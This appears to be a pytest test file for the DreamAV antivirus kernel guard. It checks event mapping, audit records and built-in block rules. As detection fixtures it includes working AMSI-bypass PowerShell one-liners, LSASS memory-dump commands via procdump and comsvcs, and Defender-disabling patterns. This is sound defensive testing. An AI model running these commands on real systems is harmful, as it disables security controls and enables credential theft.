        raw = _kernel_registry_event(
            action="monitor", blocked=False, result_status=0,
            operation_names=[op_name], extra=extra,
            target=r"HKCU\Software\DreamAVApiGuardHiveTest")
        mapped = kernel_event_to_api_call(raw)
        assert mapped["api"] == api_name, (op_name, mapped)
        assert mapped["value_name"] == "", (op_name, mapped)
        if field == "hive_file":
            assert mapped["object"].get("hive_file", "") == extra
            assert "new_name" not in mapped["object"]
        elif field == "new_name":
            assert mapped["object"]["new_name"] == new_name
            assert "hive_file" not in mapped["object"]
        else:
            assert "hive_file" not in mapped["object"] and "new_name" not in mapped["object"]

    load_raw = _kernel_registry_event(
        action="block", operation_names=["load_key"], extra=hive_file,
        target=r"\Registry\Machine\DreamAVApiGuardHiveTest")
    audit = kernel_event_audit(load_raw)
    p.validate_event(audit)
    assert audit["action"] == "kernel_api_guard_blocked"
    assert audit["object"]["hive_file"] == hive_file
    assert audit["object"]["new_name"] == ""
    assert audit["object"]["target_display"] == (
        r"\Registry\Machine\DreamAVApiGuardHiveTest (" + hive_file + ")")

    rename_audit = kernel_event_audit(_kernel_registry_event(
        action="monitor", blocked=False, result_status=0,
        operation_names=["rename_key"], extra="NewKeyName"))
    assert rename_audit["object"]["new_name"] == "NewKeyName"
    assert rename_audit["object"]["target_display"].endswith(
        r"HKCU\Software\Classes\ms-settings\Shell\Open\command -> NewKeyName")


def test_kernel_registry_query_event_mapping_and_audit():
    cases = [
        ("query_key", "NtQueryKey", "", ""),
        ("query_value", "NtQueryValueKey", "Secret", "Secret"),
        ("enumerate_key", "NtEnumerateKey", "", ""),
        ("enumerate_value", "NtEnumerateValueKey", "", ""),
    ]
    for op_name, api_name, extra, value_name in cases:
        raw = _kernel_registry_event(
            action="monitor", blocked=False, result_status=0,
            operation_names=[op_name], extra=extra,
            target=r"\Registry\Machine\SECURITY\Policy\Secrets")
        mapped = kernel_event_to_api_call(raw)
        assert mapped["api"] == api_name, (op_name, mapped)
        assert mapped["value_name"] == value_name
        assert mapped["registry_path"] == r"\Registry\Machine\SECURITY\Policy\Secrets"
        assert mapped["object"]["operation_names"] == [op_name]
        assert "hive_file" not in mapped["object"]
        assert "new_name" not in mapped["object"]

    blocked = _kernel_registry_event(
        action="block", blocked=True, result_status=0xC0000022,
        operation=ag.REG_OP_QUERY_VALUE,
        operation_names=["query_value"], extra="Default",
        target=r"HKCU\Software\DreamAVApiGuardQueryTest")
    audit = kernel_event_audit(blocked)
    p.validate_event(audit)
    assert audit["action"] == "kernel_api_guard_blocked"
    assert audit["object"]["target_display"] == (
        r"HKCU\Software\DreamAVApiGuardQueryTest\Default")
    assert audit["object"]["hive_file"] == ""
    assert "api_guard_type:registry" in audit["labels"]
    assert "api_guard_operation:4096" in audit["labels"]


def test_kernel_registry_170_event_mapping_and_audit():
    blocked = _kernel_registry_event(
        action="block", blocked=True, result_status=0xC0000022,
        operation=ag.REG_OP_SET_INFORMATION_KEY,
        operation_names=["set_information_key"],
        target=r"\Registry\Machine\SAM\SAM\Domains\Account")
    mapped = kernel_event_to_api_call(blocked)
    assert mapped["api"] == "NtSetInformationKey"
    assert mapped["value_name"] == ""
    assert mapped["registry_path"] == r"\Registry\Machine\SAM\SAM\Domains\Account"
    audit = kernel_event_audit(blocked)
    p.validate_event(audit)
    assert audit["action"] == "kernel_api_guard_blocked"
    assert audit["object"]["target_display"].endswith(
        r"\Registry\Machine\SAM\SAM\Domains\Account")
    assert "api_guard_operation:65536" in audit["labels"]

    opened = _kernel_registry_event(
        action="monitor", blocked=False, result_status=0,
        operation=ag.REG_OP_OPEN_KEY, operation_names=["open_key"],
        original_access=0x20019, applied_access=0x20019,
        target=r"\Registry\Machine\SOFTWARE\DreamAVOpenTest")
    mapped_open = kernel_event_to_api_call(opened)
    assert mapped_open["api"] == "NtOpenKey"
    assert mapped_open["object"]["desired_access"] == 0x20019
    assert mapped_open["object"]["applied_access"] == 0x20019
    audit_open = kernel_event_audit(opened)
    assert audit_open["object"]["original_access"] == 0x20019
    assert audit_open["object"]["applied_access"] == 0x20019
    assert audit_open["object"]["target_display"].endswith(
        r"\Registry\Machine\SOFTWARE\DreamAVOpenTest")

    blocked_open = _kernel_registry_event(
        action="block", blocked=True, result_status=0xC0000022,
        operation=ag.REG_OP_OPEN_KEY, operation_names=["open_key"],
        original_access=0x20019, applied_access=0,
        target=r"\Registry\Machine\SOFTWARE\DreamAVOpenTest")
    assert kernel_event_to_api_call(blocked_open)["object"]["applied_access"] == 0

    security = _kernel_registry_event(
        action="monitor", blocked=False, result_status=0,
        operation=ag.REG_OP_QUERY_SECURITY, operation_names=["query_security"],
        target=r"\Registry\Machine\SECURITY\Policy\Secrets")
    mapped_security = kernel_event_to_api_call(security)
    assert mapped_security["api"] == "NtQuerySecurityObject"
    assert mapped_security["value_name"] == ""
    assert "desired_access" not in mapped_security["object"]


def test_manager_auto_mode_tracks_guard_mode_and_ingests_kernel_events():
    fake = FakeApiGuardClient()
    emitted: list[dict] = []
    manager = ApiDefenseManager(
        {"mode": "monitor", "kernel_guard_poll_interval": 0.1},
        on_event=emitted.append, kernel_client_factory=lambda: fake)
    status = manager.start_kernel_guard()
    assert status["owned"] is True
    assert fake.mode == "monitor"
    assert status["anchor_pid"] == os.getpid()
    assert manager.status()["kernel_policy"] == {
        "enabled": True, "mode": "auto", "effective_mode": "monitor",
        "anchor": True, "builtin_rules": True, "poll_interval": 0.1,
    }

    # auto: guard protect -> driver block; explicit override respected.
    manager.configure({"mode": "protect"})
    assert fake.mode == "block"
    assert manager.status()["kernel_policy"]["effective_mode"] == "block"
    manager.configure({"kernel_guard_mode": "monitor"})
    assert fake.mode == "monitor"
    assert manager.kernel_guard_status()["requested_mode"] == "monitor"
    assert manager.kernel_guard_status()["mode"] == "monitor"
    manager.set_kernel_guard_mode("block")
    assert fake.mode == "block"
    # Custom system-tenant rules survive mode synchronization.
    custom = [{"type": "registry", "action": "monitor", "caller": "*",
               "target": r"HKCU\Software\MainCustom", "operations": ["set_value"]}]
    manager.refresh_kernel_rules(custom)
    assert len(fake.rules) == 1 and manager.status()["kernel_policy"]["builtin_rules"] is False
    manager.set_kernel_guard_mode("auto")
    assert fake.mode == "block" and len(fake.rules) == 1
    # Explicit builtin toggle re-installs DreamAV's 335 built-in system rules.
    manager.configure({"kernel_guard_builtin_rules": True})
    assert len(fake.rules) == 335 and manager.status()["kernel_policy"]["builtin_rules"] is True
    with pytest.raises(ValueError):
        manager.configure({"kernel_guard_mode": "off"})
    with pytest.raises(ValueError):
        manager.configure({"kernel_guard_poll_interval": 0.01})
    with pytest.raises(ValueError):
        manager.configure({"kernel_guard_enabled": "yes"})

    # Kernel credential access event flows into behavior chain + audit event.
    result = manager.ingest_kernel_event(_kernel_process_event())
    assert result["ok"] is True
    assert result["events"], "kernel event should trigger credential_access finding"
    assert result["events"][0]["event"] == "api_call"
    assert result["events"][0]["subject"]["pid"] == 4321
    assert result["events"][0]["object"]["api"] == "NtOpenProcess"
    assert result["audit"]["event"] == "kernel_api_guard_event"
    assert result["audit"]["action"] == "kernel_api_guard_blocked"
    assert any(e.get("event") == "api_call" for e in emitted)
    assert any(e.get("event") == "kernel_api_guard_event" for e in emitted)
    # Invalid event is counted, never raises.
    bad = manager.ingest_kernel_event({"type": "nope"})
    assert bad["ok"] is False
    assert manager.status()["stats"]["kernel_invalid"] == 1

    # Disabling kernel guard stops session and releases tenant 0 only.
    manager.configure({"kernel_guard_enabled": False})
    stopped = manager.kernel_guard_status()
    assert stopped["owned"] is False and stopped["running"] is False
    assert fake.mode == "monitor" and fake.rules == [] and fake.anchor_pid == 0
    assert manager.start_kernel_guard()["owned"] is False


def test_kernel_registry_and_process_events_close_behavior_chain_loop():
    fake = FakeApiGuardClient()
    manager = ApiDefenseManager(
        {"mode": "monitor", "kernel_guard_poll_interval": 0.1},
        kernel_client_factory=lambda: fake)
    cases = [
        (_kernel_registry_event(), "uac_bypass"),
        (_kernel_registry_event(
            type="registry", action="monitor", blocked=False, result_status=0,
            target=r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
            extra="Shell"), "persistence_abuse"),
        (_kernel_registry_event(
            type="registry", action="monitor", blocked=False, result_status=0,
            target=r"HKCU\Software\Classes\CLSID\{11111111-2222-3333-4444-555555555555}\InprocServer32",
            extra="(Default)"), "com_hijack"),
        (_kernel_registry_event(
            type="registry", action="monitor", blocked=False, result_status=0,
            target=r"HKLM\SYSTEM\CurrentControlSet\Services\EvilSvc",
            extra="ImagePath"), "persistence_abuse"),
        (_kernel_registry_event(
            type="registry", action="block", blocked=True,
            target=r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe",
            extra="Debugger"), "persistence_abuse"),
        (_kernel_process_event(
            type="process_create", action="block",
            target=r"C:\Windows\System32\schtasks.exe",
            extra='schtasks.exe /create /tn X /tr "powershell.exe -EncodedCommand AAAA"'),
         "scheduled_task_abuse"),
    ]
    for index, (row, expected_detector) in enumerate(cases):
        row["caller_pid"] = 4300 + index  # avoid same-process cooldown dedupe
        result = manager.ingest_kernel_event(row)
        assert result["ok"] is True, row
        assert result["audit"]["event"] == "kernel_api_guard_event"
        detectors = {e.get("object", {}).get("detector")
                     for e in result["events"] if e.get("event") == "api_call"}
        assert expected_detector in detectors, (expected_detector, result["events"])
    stats = manager.status()["stats"]
    assert stats["kernel_events"] == len(cases)
    assert stats["kernel_findings"] >= len(cases)


def test_kernel_image_and_thread_create_hooks_map_and_close_behavior_chain():
    image_rule = ag.normalize_rule({
        "type": "kernel_image", "action": "monitor", "caller": "*",
        "target": r"*\Temp\*", "value": "kernel", "operations": ["load"],
    })
    assert image_rule["type"] == ag.RULE_KERNEL_IMAGE
    assert image_rule["operations"] == ag.IMAGE_OP_LOAD
    thread_rule = ag.normalize_rule({
        "type": "thread_create", "action": "monitor", "caller": r"*\Temp\*",
        "target": "*", "operations": ["create"],
    })
    assert thread_rule["type"] == ag.RULE_THREAD_CREATE
    assert thread_rule["operations"] == ag.THREAD_OP_CREATE
    for bad in (
        {"type": "kernel_image", "action": "block", "target": r"*\Temp\*", "value": "kernel"},
        {"type": "thread_create", "action": "block", "target": "*"},
        {"type": "kernel_image", "action": "monitor", "target": "*", "value": "other"},
        {"type": "thread_create", "action": "monitor", "target": "*", "value": "x"},
        {"type": "thread_create", "action": "monitor", "target": "*", "operations": ["load"]},
    ):
        with pytest.raises(ValueError):
            ag.normalize_rule(bad)

    image_event = _kernel_process_event(
        type="kernel_image", type_code=ag.RULE_KERNEL_IMAGE,
        action="monitor", action_code=ag.ACTION_MONITOR, blocked=False,
        result_status=0, original_access=0, applied_access=0,
        operation=ag.IMAGE_OP_LOAD, operation_names=["load"],
        caller_pid=5101, target_pid=0,
        caller=r"C:\Windows\System32\services.exe",
        target=r"\SystemRoot\Temp\evil.sys", extra="kernel",
    )
    api = kernel_event_to_api_call(image_event)
    assert api["api"] == "NtLoadDriver" and api["driver_path"] == r"\SystemRoot\Temp\evil.sys"
    assert api["object"]["image_kind"] == "kernel"
    audit = kernel_event_audit(image_event)
    p.validate_event(audit)
    assert audit["category"] == "driver" and audit["object"]["type"] == "kernel_image"
    manager = ApiDefenseManager(
        {"mode": "monitor", "kernel_guard_poll_interval": 0.1},
        kernel_client_factory=lambda: FakeApiGuardClient())
    image_result = manager.ingest_kernel_event(image_event)
    assert image_result["ok"] is True, image_result
    assert image_result["audit"]["event"] == "kernel_api_guard_event"
    detectors = {e.get("object", {}).get("detector")
                 for e in image_result["events"] if e.get("event") == "api_call"}
    assert "driver_load_abuse" in detectors, image_result["events"]

    thread_event = _kernel_process_event(
        type="thread_create", type_code=ag.RULE_THREAD_CREATE,
        action="monitor", action_code=ag.ACTION_MONITOR, blocked=False,
        result_status=0, original_access=0, applied_access=0,
        operation=ag.THREAD_OP_CREATE, operation_names=["create"],
        caller_pid=5102, target_pid=500,
        caller=r"C:\Users\Public\dropper.exe",
        target=r"C:\Windows\System32\lsass.exe", extra="7788",
    )
    api_thread = kernel_event_to_api_call(thread_event)
    assert api_thread["api"] == "NtCreateThreadEx"
    assert api_thread["thread_id"] == 7788 and api_thread["remote"] is True
    assert api_thread["target_image"].endswith("lsass.exe")
    audit_thread = kernel_event_audit(thread_event)
    p.validate_event(audit_thread)
    assert audit_thread["category"] == "process"
    assert audit_thread["object"]["type"] == "thread_create"
    thread_result = manager.ingest_kernel_event(thread_event)
    assert thread_result["ok"] is True, thread_result
    assert thread_result["audit"]["event"] == "kernel_api_guard_event"

def test_round18_high_confidence_rules_and_false_positive_guards():
    import fnmatch

    rules = builtin_system_rules()
    assert len(rules) == 335
    assert ag.MAX_RULES - len(rules) == 177

    # process_access: Sense helper processes are full-mask block targets.
    core = {(r["target"].lower(), r["access_mask"]) for r in rules
            if r["type"] == "process_access" and r["action"] == "block"}
    assert ("sense*.exe", rulepack.PROCESS_STRIP_MASK) in core
    assert ("mssense.exe", rulepack.PROCESS_STRIP_MASK) in core

    # registry blocks: logon shell hijack, WDigest cleartext credentials and
    # executable file-class command handlers.
    reg_blocks = {r["target"].lower() for r in rules
                  if r["type"] == "registry" and r["action"] == "block"}
    for target in (
        r"hklm\software\microsoft\windows nt\currentversion\winlogon",
        r"hklm\system\currentcontrolset\control\securityproviders\wdigest",
        r"hklm\software\classes\batfile\shell\open\command",
        r"hklm\software\classes\cmdfile\shell\open\command",
        r"hklm\software\classes\comfile\shell\open\command",
        r"hklm\software\classes\piffile\shell\open\command",
        r"hklm\software\classes\scrfile\shell\open\command",
    ):
        assert target in reg_blocks, target
    value_blocks = {(r["target"].lower(), r["value"].lower(), tuple(r["operations"]))
                    for r in rules if r["type"] == "registry"
                    and r["action"] == "block" and r["value"]}
    assert (r"hklm\software\microsoft\windows nt\currentversion\winlogon",
            "shell", ("set_value",)) in value_blocks
    assert (r"hklm\system\currentcontrolset\control\securityproviders\wdigest",
            "useLogonCredential".lower(), ("set_value",)) in value_blocks

    # registry monitors: user+machine policy keys, hidden accounts, print drivers.
    reg_monitors = {r["target"].lower() for r in rules
                    if r["type"] == "registry" and r["action"] == "monitor"}
    assert r"\registry\*\*software\microsoft\windows\currentversion\policies\explorer" in reg_monitors
    assert r"hklm\software\microsoft\windows nt\currentversion\winlogon\specialaccounts*" in reg_monitors
    assert r"hklm\system\currentcontrolset\control\print\environments*" in reg_monitors

    pc_blocks = {(r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create"
                 and r["action"] == "block"}
    for target, value in (
        ("sc.exe", "*config*windefend*start*=*demand*"),
        ("sc.exe", "*config*wscsvc*start*=*demand*"),
        ("sc.exe", "*config*mpssvc*start*=*demand*"),
        ("sc.exe", "*config*sense*start*=*demand*"),
        ("sc.exe", "*config*securityhealthservice*start*=*demand*"),
        ("sc.exe", "*delete*wscsvc*"),
        ("sc.exe", "*delete*sense*"),
        ("p*w*sh*.exe", "*set-service*w*defend*manual*"),
        ("p*w*sh*.exe", "*set-service*manual*w*defend*"),
        ("p*w*sh*.exe", "*set-service*mpssvc*manual*"),
        ("p*w*sh*.exe", "*set-service*manual*mpssvc*"),
        ("p*w*sh*.exe", "*set-service*firewall*manual*"),
        ("p*w*sh*.exe", "*set-service*manual*firewall*"),
        ("p*w*sh*.exe", "*set-service*wscsvc*manual*"),
        ("p*w*sh*.exe", "*set-service*manual*wscsvc*"),
        ("p*w*sh*.exe", "*set-service*sense*manual*"),
        ("p*w*sh*.exe", "*set-service*manual*sense*"),
        ("p*w*sh*.exe", "*set-mppreference*-disable* 1*"),
        ("p*w*sh*.exe", "*set-mppreference*-disable* true*"),
        ("p*w*sh*.exe", r"*mppreference*exclusion*\users\public*"),
        ("p*w*sh*.exe", r"*mppreference*exclusion*\downloads*"),
        ("p*w*sh*.exe", r"*mppreference*exclusion*\appdata*"),
        ("p*w*sh*.exe", r"*mppreference*exclusion*\temp*"),
        ("schtasks.exe", "*change*windows defender*disable*"),
        ("schtasks.exe", "*disable*windows defender*"),
        ("schtasks.exe", "*delete*windows defender*"),
        ("rundll32.exe", "*vbscript:*"),
        ("mshta.exe", r"*\appdata\*"),
        ("p*w*sh*.exe", "*amsiinitfailed*"),
        ("p*w*sh*.exe", "*amsiutils*getfield*"),
        ("p*w*sh*.exe", "*amsiutils*setvalue*"),
        ("p*w*sh*.exe", "*amsiscanbuffer*virtualprotect*"),
        ("p*w*sh*.exe", "*amsiscanbuffer*writeprocessmemory*"),
        ("p*w*sh*.exe", "*amsi.dll*virtualprotect*"),
        ("p*w*sh*.exe", "*complus_etwenabled=0*"),
        ("p*w*sh*.exe", "*amsi bypass*"),
        ("p*w*sh*.exe", "*amsi-bypass*"),
        ("p*w*sh*.exe", "*amsi_bypass*"),
    ):
        assert (target, value) in pc_blocks, (target, value)

    for command, pattern in (
        (r"powershell -c $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');"
         r"$a.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
         "*amsiinitfailed*"),
        (r"powershell -c $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');"
         r"$a.GetField('amsiContext','NonPublic,Static').SetValue($null,[IntPtr]::Zero)",
         "*amsiutils*setvalue*"),
        (r"powershell -c $p=[Runtime.InteropServices.Marshal]::GetProcAddress("
         r"$m,'AmsiScanBuffer'); VirtualProtect($p,0x1000,0x40,[ref]$old)",
         "*amsiscanbuffer*virtualprotect*"),
        (r"cmd /c set COMPlus_ETWEnabled=0 && powershell -nop -c whoami",
         "*complus_etwenabled=0*"),
        ("powershell -File amsi-bypass.ps1", "*amsi-bypass*"),
    ):
        assert fnmatch.fnmatchcase(command.lower(), pattern), (command, pattern)
    for command in (
        "powershell -NoProfile -Command Get-Process",
        r"powershell -ExecutionPolicy Bypass -File C:\Tools\amsi_audit.ps1",
        r"powershell -c echo AmsiScanBuffer documentation",
        r"cmd /c set COMPlus_ETWEnabled=1 && echo 0",
    ):
        for pattern in (
            "*amsiinitfailed*", "*amsiutils*getfield*", "*amsiutils*setvalue*",
            "*amsiscanbuffer*virtualprotect*", "*amsiscanbuffer*writeprocessmemory*",
            "*amsi.dll*virtualprotect*", "*complus_etwenabled=0*",
            "*amsi bypass*", "*amsi-bypass*", "*amsi_bypass*",
        ):
            assert not fnmatch.fnmatchcase(command.lower(), pattern), (command, pattern)

    # Signed LOLBin / minidumper LSASS dump tools: block only when lsass is named.
    for target, value in (
        ("*minidumper*.exe", "*lsass*"),
        ("*minidump64*.exe", "*lsass*"),
        ("*createdump*.exe", "*lsass*"),
        ("*sqldumper*.exe", "*lsass*"),
        ("*procdump*.exe", "*lsass*"),
        ("*rundll32*.exe", "*comsvcs*lsass*"),
    ):
        assert (target, value) in pc_blocks, (target, value)
    for image, command, target, pattern in (
        (r"C:\Tools\minidumper.exe", r"minidumper.exe -n -t 0x2 lsass_gitmd 1468",
         "*minidumper*.exe", "*lsass*"),
        (r"C:\Tools\minidump64.exe", r"minidump64.exe 700 lsass.dmp",
         "*minidump64*.exe", "*lsass*"),
        (r"C:\Tools\procdump.exe", r"procdump.exe -ma lsass.exe out.dmp",
         "*procdump*.exe", "*lsass*"),
        (r"C:\Windows\System32\rundll32.exe",
         r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 640 C:\Temp\lsass.dmp full",
         "*rundll32*.exe", "*comsvcs*lsass*"),
    ):
        assert fnmatch.fnmatchcase(image.lower(), target), (image, target)
        assert fnmatch.fnmatchcase(command.lower(), pattern), (command, pattern)
    for image, command, target, pattern in (
        (r"C:\Tools\minidumper.exe", r"minidumper.exe -n -t 0x2 app_crash 1468",
         "*minidumper*.exe", "*lsass*"),
        (r"C:\Tools\minidumper.exe", r"minidumper.exe -n -t 0x2 crashdump 1468",
         "*minidumper*.exe", "*lsass*"),
        (r"C:\Windows\System32\rundll32.exe", r"rundll32.exe comsvcs.dll, MiniDump 640 app.dmp full",
         "*rundll32*.exe", "*comsvcs*lsass*"),
        (r"C:\Tools\procdump.exe", r"procdump.exe -ma 1468 out.dmp",
         "*procdump*.exe", "*lsass*"),
    ):
        assert not (fnmatch.fnmatchcase(image.lower(), target)
                    and fnmatch.fnmatchcase(command.lower(), pattern)), (image, command)

    # False-positive guards: re-enabling Defender, automatic service repair and
    # Program Files exclusions must not match the new block patterns.
    for command in (
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring $false",
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring 0",
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring False",
    ):
        assert not fnmatch.fnmatchcase(command.lower(), "*set-mppreference*-disable*$true*")
        assert not fnmatch.fnmatchcase(command.lower(), "*set-mppreference*-disable* 1*")
        assert not fnmatch.fnmatchcase(command.lower(), "*set-mppreference*-disable* true*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Set-Service -Name WinDefend -StartupType Automatic".lower(),
        "*set-service*w*defend*manual*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Add-MpPreference -ExclusionPath 'C:\\Program Files\\Corp'".lower(),
        r"*mppreference*exclusion*\users\public*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Add-MpPreference -ExclusionPath 'C:\\Program Files\\Corp'".lower(),
        r"*mppreference*exclusion*\downloads*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Add-MpPreference -ExclusionPath 'C:\\Program Files\\Corp'".lower(),
        r"*mppreference*exclusion*\appdata*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Add-MpPreference -ExclusionPath 'C:\\Program Files\\Corp'".lower(),
        r"*mppreference*exclusion*\temp*")

    pc_monitors = {(r["target"].lower(), r["value"].lower())
                   for r in rules if r["type"] == "process_create"
                   and r["action"] == "monitor"}
    assert ("netsh.exe", "*advfirewall*reset*") in pc_monitors
    assert ("netsh.exe", "*firewall*opmode*disable*") in pc_monitors
    image_monitors = {(r["target"].lower(), r["value"]) for r in rules
                      if r["type"] == "kernel_image"}
    assert (r"*\users\*", "kernel") in image_monitors
    assert (r"*\recycle.bin\*", "kernel") in image_monitors
    thread_targets = {r["target"].lower() for r in rules
                      if r["type"] == "thread_create"}
    for target in ("*explorer.exe", "*spoolsv.exe", "*wmiprvse.exe",
                   "*searchindexer.exe", "*sgrmbroker.exe"):
        assert target in thread_targets, target
